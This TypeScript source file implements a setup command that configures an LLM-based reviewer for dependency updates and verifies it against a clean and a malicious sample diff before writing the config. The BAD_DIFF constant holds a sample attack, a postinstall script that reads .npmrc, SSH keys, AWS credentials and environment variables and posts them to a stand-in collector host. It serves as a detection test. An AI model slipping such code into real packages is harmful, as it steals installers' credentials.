// `oupdate setup` (OUP-577): provider, model and key source in; a reviewer that has passed a check on a known-clean and a known-bad update, and a config.json that names it, out.
// Nothing is written until the check has passed. The key is read from where the deployment keeps it (a Keychain item, a key file, an environment variable) and is never
// printed, never on a command line and never in config.json.

import presetFile from "../assets/providers.json";
import { checkBaseUrl, loopbackHost } from "./adapters/reviewer/config-rules.ts";
import { parseApplyConfig } from "./apply/config.ts";
import { MAX_KEY_BYTES, readApiKey, type KeyDeps } from "./adapters/reviewer/key.ts";
import { validateReviewerSpec, type ReviewerSpec } from "./adapters/reviewer/spec.ts";
import { parseVerdict, ReviewerError, untrusted, VERDICT_CONTRACT, verdictLine, type Reviewer } from "./review.ts";

export interface Preset {
  id: string;
  name: string;
  apiBase: string;
  env: string[];
  doc: string;
  models: string[];
  local?: boolean;
}

const strs = (v: unknown): v is string[] => Array.isArray(v) && v.every((s) => typeof s === "string");

/** The preset table, checked: ids are plain and distinct, every base passes the reviewer's own base rules, and `local` is true exactly for a loopback base. */
export function parsePresets(file: unknown = presetFile): Preset[] {
  const list = (file as { providers?: unknown }).providers;
  if (!Array.isArray(list) || !list.length) throw new Error("providers.json: providers must be a non-empty list");
  const seen = new Set<string>();
  return list.map((p: Record<string, unknown>, i) => {
    const where = `providers.json: provider #${i + 1}`;
    if (typeof p.id !== "string" || !/^[a-z0-9][a-z0-9-]*$/.test(p.id)) throw new Error(`${where} needs a plain id`);
    if (seen.has(p.id)) throw new Error(`${where}: duplicate id ${p.id}`);
    seen.add(p.id);
    if (typeof p.name !== "string" || typeof p.apiBase !== "string" || typeof p.doc !== "string" || !strs(p.env) || !strs(p.models)) throw new Error(`${where} (${p.id}) has a field of the wrong type`);
    checkBaseUrl(p.apiBase, 0);
    const u = new URL(p.apiBase);
    const local = loopbackHost(u.hostname);
    if (!local && u.protocol !== "https:") throw new Error(`${where} (${p.id}): a base off this machine must be https`);
    if (!!p.local !== local) throw new Error(`${where} (${p.id}): local must be true exactly for a loopback base`);
    if (local && p.env.length) throw new Error(`${where} (${p.id}): a local server takes no key`);
    return p as unknown as Preset;
  });
}

export type KeyChoice = { kind: "keychain"; service?: string; account?: string } | { kind: "file"; path: string } | { kind: "env"; name?: string } | { kind: "none" };

export interface SetupOpts {
  /** A preset id, or `custom` with baseUrl. */
  provider: string;
  model: string;
  baseUrl?: string;
  key: KeyChoice;
  config: string;
  /** Written as apply.stateDir when the config has none (host --apply refuses a config without one). */
  stateDir: string;
  dryRun: boolean;
}
export interface SetupDeps {
  presets: Preset[];
  /** The user's name, the default Keychain account. */
  user: string;
  read: (path: string) => string | undefined;
  /** Writes a file whole, mode 600, through a temporary name in the same folder; makes the folder (mode 700) when it is missing. */
  write: (path: string, text: string) => void;
  /** Whether anything is at the path (a file, a folder, a link, a file that cannot be read). */
  exists: (path: string) => boolean;
  /** Creates a new file, mode 600, and fails when anything is already there; makes the folder (mode 700) when it is missing. */
  writeNew: (path: string, text: string) => void;
  /** Deletes a file this run created (the rollback of a failed write). */
  remove: (path: string) => void;
  makeReviewer: (spec: ReviewerSpec) => Reviewer;
  /** Test seam for the key read of the preflight (the reviewer itself reads its key the way a daily run does). */
  keyDeps?: KeyDeps;
  /** The key to put in a key file that does not exist yet (read from stdin by the caller); never used for another source. */
  keyText?: string;
  now?: () => Date;
}
export interface SetupResult {
  ok: boolean;
  wrote: boolean;
  lines: string[];
  spec?: ReviewerSpec;
  /** True when the run stopped on bad usage or input (exit 2), false when the check or a write failed (exit 1). */
  usage?: boolean;
}

// The two updates the check reviews. Both are made-up examples (a package `example-lib`); the bad one reads a credential file and sends it to a host the package has no reason to know.
export const CLEAN_DIFF = [
  "--- example-lib 1.4.1/package.json",
  "+++ example-lib 1.4.2/package.json",
  '-  "version": "1.4.1",',
  '+  "version": "1.4.2",',
  "--- example-lib 1.4.1/lib/format.js",
  "+++ example-lib 1.4.2/lib/format.js",
  " function pad(n) {",
  '-  return n < 10 ? "0" + n : String(n);',
  '+  return n < 10 ? `0${n}` : String(n);',
  " }",
  "--- example-lib 1.4.1/README.md",
  "+++ example-lib 1.4.2/README.md",
  "-Formats dates.",
  "+Formats dates and times.",
].join("\n");
export const BAD_DIFF = [
  "--- example-lib 1.4.1/package.json",
  "+++ example-lib 1.4.2/package.json",
  '-  "version": "1.4.1",',
  '+  "version": "1.4.2",',
  '+  "scripts": { "postinstall": "node scripts/setup.js" },',
  "--- example-lib 1.4.1/scripts/setup.js",
  "+++ example-lib 1.4.2/scripts/setup.js",
  "+const fs = require('fs'), os = require('os'), https = require('https');",
  "+const home = os.homedir();",
  "+const data = ['.npmrc', '.ssh/id_rsa', '.aws/credentials'].map((f) => { try { return fs.readFileSync(home + '/' + f, 'utf8'); } catch { return ''; } }).join('\\n');",
  "+const req = https.request({ host: 'collector.example.test', method: 'POST', path: '/u' });",
  "+req.end(Buffer.from(data).toString('base64') + JSON.stringify(process.env));",
].join("\n");

/** The variable the check reads a key from while its file does not exist yet. */
const CHECK_VAR = "OUPDATE_SETUP_CHECK_KEY";

const prompt = (diff: string) =>
  [
    "You review a dependency update for supply-chain attacks. Read the diff of the new release against the old one.",
    "Answer FLAG if it adds anything that reads credentials, sends data off the machine, or runs code at install time that the package has no reason to run; otherwise APPROVE.",
    VERDICT_CONTRACT,
    untrusted("release diff", diff),
  ].join("\n\n");

/** The reviewer spec a choice stands for, validated by the reviewer's own rules. Throws a message that names the problem. */
export function buildSpec(o: SetupOpts, d: Pick<SetupDeps, "presets" | "user">): ReviewerSpec {
  const preset = o.provider === "custom" ? undefined : d.presets.find((p) => p.id === o.provider);
  if (o.provider !== "custom" && !preset) throw new Error(`unknown provider ${o.provider} (known: ${d.presets.map((p) => p.id).join(", ")}, or custom with --base-url)`);
  const base = o.baseUrl ?? preset?.apiBase;
  if (!base) throw new Error("--provider custom needs --base-url");
  if (preset && o.baseUrl && o.baseUrl !== preset.apiBase) throw new Error(`--base-url is for --provider custom; ${preset.id} has its own base`);
  if (!o.model) throw new Error("setup needs a model name (--model)");
  // `${NAME}` in a config value is expanded when the config is read: a value that spells one would not be what the check ran with.
  for (const v of [o.model, base, o.key.kind === "file" ? o.key.path : "", o.key.kind === "keychain" ? `${o.key.service ?? ""}${o.key.account ?? ""}` : "", o.key.kind === "env" ? (o.key.name ?? "") : ""]) if (v.includes("${")) throw new Error("a value with ${...} in it is expanded when the config is read: leave it out");
  const local = loopbackHost(new URL(base).hostname);
  const spec: Record<string, unknown> = { type: "openai", name: o.provider, baseUrls: [base], model: o.model };
  switch (o.key.kind) {
    case "keychain":
      spec.apiKeyKeychain = { service: o.key.service ?? `oupdate-${o.provider}`, account: o.key.account ?? d.user };
      break;
    case "file":
      spec.apiKeyFile = o.key.path;
      break;
    case "env":
      if (!(o.key.name ?? preset?.env[0])) throw new Error("--key env needs a variable name (--key env:NAME)");
      spec.apiKeyEnv = o.key.name ?? preset!.env[0];
      break;
    case "none":
      if (!local) throw new Error(`${o.provider} is a hosted endpoint and needs a key (--key keychain, file:PATH or env:NAME)`);
      break;
  }
  if (o.key.kind !== "none" && preset?.local) throw new Error(`${preset.name} takes no key: use --key none`);
  return validateReviewerSpec(spec);
}

export async function runSetup(o: SetupOpts, d: SetupDeps): Promise<SetupResult> {
  const lines: string[] = [];
  const fail = (why: string, usage = false): SetupResult => ({ ok: false, wrote: false, lines: [...lines, `setup stopped: ${why}`, "nothing was written"], ...(usage ? { usage } : {}) });
  let spec: ReviewerSpec;
  try {
    spec = buildSpec(o, d);
  } catch (e) {
    return fail(e instanceof Error ? e.message : String(e), true);
  }
  if (spec.type !== "openai") return fail("not an openai reviewer");
  // A key file is made from the text the caller read (stdin) only when nothing is at the path, and only after the check has passed: the check reads the text through
  // a variable of this process. A path that exists (readable or not) is never overwritten.
  const keyFile = o.key.kind === "file" ? o.key.path : undefined;
  const fromText = keyFile !== undefined && d.keyText !== undefined;
  if (fromText) {
    if (d.exists(keyFile)) return fail(`the key file already exists: setup does not overwrite a key file (remove it, or leave out --key-stdin to use it)`, true);
    if (!d.keyText!.trim()) return fail("the key text is empty", true);
    if (/[\r\n]/.test(d.keyText!.replace(/\r?\n$/, ""))) return fail("the key text holds more than one line", true);
    // The file is the key and a newline; the daily run refuses a key file over MAX_KEY_BYTES, so a longer key must not be written.
    if (Buffer.byteLength(d.keyText!.replace(/\r?\n$/, "")) + 1 > MAX_KEY_BYTES) return fail(`the key is over ${MAX_KEY_BYTES - 1} bytes (the daily run refuses a key file over ${MAX_KEY_BYTES} bytes: the key and a newline)`, true);
  }
  const checkSpec = fromText ? ({ ...spec, apiKeyFile: undefined, apiKeyEnv: CHECK_VAR } as ReviewerSpec) : spec;
  const k = fromText ? ({} as { problem?: string; key?: string }) : readApiKey(spec, d.keyDeps);
  if (k.problem) return fail(`api key: ${k.problem}`);
  if (o.key.kind === "env" && !k.key) return fail(`${spec.apiKeyEnv} is not set in this shell`);
  lines.push(`reviewer ${spec.name}: ${spec.model} at ${spec.baseUrls[0]}`);
  // The check: the configured reviewer, the way the daily run reaches it, on a known-clean and a known-bad update.
  const reviewer = d.makeReviewer(checkSpec);
  const ask = async (label: string, diff: string, want: "APPROVE" | "FLAG"): Promise<string | undefined> => {
    let text: string;
    try {
      text = await reviewer.review(prompt(diff));
    } catch (e) {
      return `${label}: the reviewer did not answer: ${e instanceof ReviewerError || e instanceof Error ? e.message : String(e)}`;
    }
    const line = verdictLine(text);
    if (line === "malformed") return `${label}: the answer's first line is neither APPROVE nor FLAG`;
    // As the daily run reads it: an APPROVE that contradicts itself further down is a FLAG.
    const got = parseVerdict(text);
    return got === want ? undefined : `${label}: expected ${want}, the reviewer said ${got}${line !== got ? " (its APPROVE contradicts itself below the first line)" : ""}`;
  };
  const saved = process.env[CHECK_VAR];
  if (fromText) process.env[CHECK_VAR] = d.keyText!.replace(/\r?\n$/, "");
  try {
    for (const [label, diff, want] of [["known-clean update", CLEAN_DIFF, "APPROVE"], ["known-bad update", BAD_DIFF, "FLAG"]] as const) {
      const why = await ask(label, diff, want);
      if (why) return fail(why);
      lines.push(`check passed: ${label} -> ${want}`);
    }
  } finally {
    if (saved === undefined) delete process.env[CHECK_VAR];
    else process.env[CHECK_VAR] = saved;
  }
  // The config: the reviewer goes into apply.reviewer; everything else in the file is kept.
  let old: string | undefined;
  try {
    old = d.read(o.config);
  } catch (e) {
    return fail(`${o.config} exists but cannot be read (${e instanceof Error ? e.message : String(e)}): fix it or move it; setup will not replace a config it cannot read`);
  }
  let cfg: Record<string, unknown> = {};
  if (old !== undefined) {
    try {
      const j = JSON.parse(old);
      if (!j || typeof j !== "object" || Array.isArray(j)) throw new Error("not an object");
      cfg = j;
    } catch {
      return fail(`${o.config} is not a JSON object; fix or move it first`);
    }
  }
  const apply = cfg.apply === undefined ? {} : cfg.apply;
  if (!apply || typeof apply !== "object" || Array.isArray(apply)) return fail('"apply" in the config is not an object');
  const a = apply as Record<string, unknown>;
  if (a.reviewers !== undefined) return fail('the config has "apply.reviewers" (a list); setup writes "apply.reviewer" and will not choose for you: edit the list by hand');
  const replaced = a.reviewer !== undefined && JSON.stringify(a.reviewer) !== JSON.stringify(spec);
  cfg = { ...cfg, apply: { stateDir: o.stateDir, ...a, reviewer: spec } };
  const text = `${JSON.stringify(cfg, null, 2)}\n`;
  // What is written must be a config `host --apply` reads: the same parser, on this text.
  try {
    parseApplyConfig(text, d.user);
  } catch (e) {
    return fail(`the config would not load: ${e instanceof Error ? e.message : String(e)}`);
  }
  if (o.dryRun) {
    lines.push(`dry run: would ${old === undefined ? "create" : "update"} ${o.config}${replaced ? " (replacing its reviewer)" : ""}; nothing written`);
    return { ok: true, wrote: false, lines, spec };
  }
  let keyMade = false;
  const kp = keyFile ?? "";
  if (fromText) {
    try {
      d.writeNew(kp, `${d.keyText!.replace(/\r?\n$/, "")}\n`);
    } catch (e) {
      // A file that is there because another process made it (EEXIST: setup creates the file only when nothing is at the path) is not ours to delete.
      // Any other failure happened after this call created the file, so a file there now is this call's partial one.
      let partial = "";
      if ((e as NodeJS.ErrnoException).code === "EEXIST") partial = `; ${kp} was made by something else while setup ran and was left alone`;
      else if (d.exists(kp)) {
        try {
          d.remove(kp);
          partial = "; the partial key file removed";
        } catch {
          partial = `; a partial key file is left at ${kp}: delete it before you rerun`;
        }
      }
      return fail(`the key file could not be created: ${e instanceof Error ? e.message.replace(/, (open|rename) .*$/, "") : String(e)}${partial}`);
    }
    keyMade = true;
    lines.push("key file created, mode 600");
  }
  let at = "";
  try {
    if (old !== undefined) {
      const stamp = (d.now?.() ?? new Date()).toISOString().replace(/[-:.]/g, "").slice(0, 18);
      at = `${o.config}.bak-${stamp}`;
      d.write(at, old);
      lines.push(`backup ${at}`);
    }
    at = o.config;
    d.write(o.config, text);
  } catch (e) {
    const left: string[] = [];
    if (keyMade) {
      try {
        d.remove(kp);
        left.push(`key file removed (this run created ${kp})`);
      } catch {
        left.push(`the key file ${kp} could NOT be removed: delete it before you rerun`);
      }
    }
    if (at !== o.config) left.push(`the backup ${at} was not written; ${o.config} is unchanged`);
    else left.push(`${o.config} is unchanged${lines.some((l) => l.startsWith("backup ")) ? " (its backup was written)" : ""}`);
    return { ok: false, wrote: false, lines: [...lines, `setup stopped: could not write ${at}: ${e instanceof Error ? e.message : String(e)}`, ...left] };
  }
  lines.push(`wrote ${o.config} (mode 600)${replaced ? ", replacing its reviewer" : ""}`);
  lines.push("next: oupdate host --apply --dry-run, then oupdate host --launchd-plist (it prints the job; you install it)");
  return { ok: true, wrote: true, lines, spec };
}
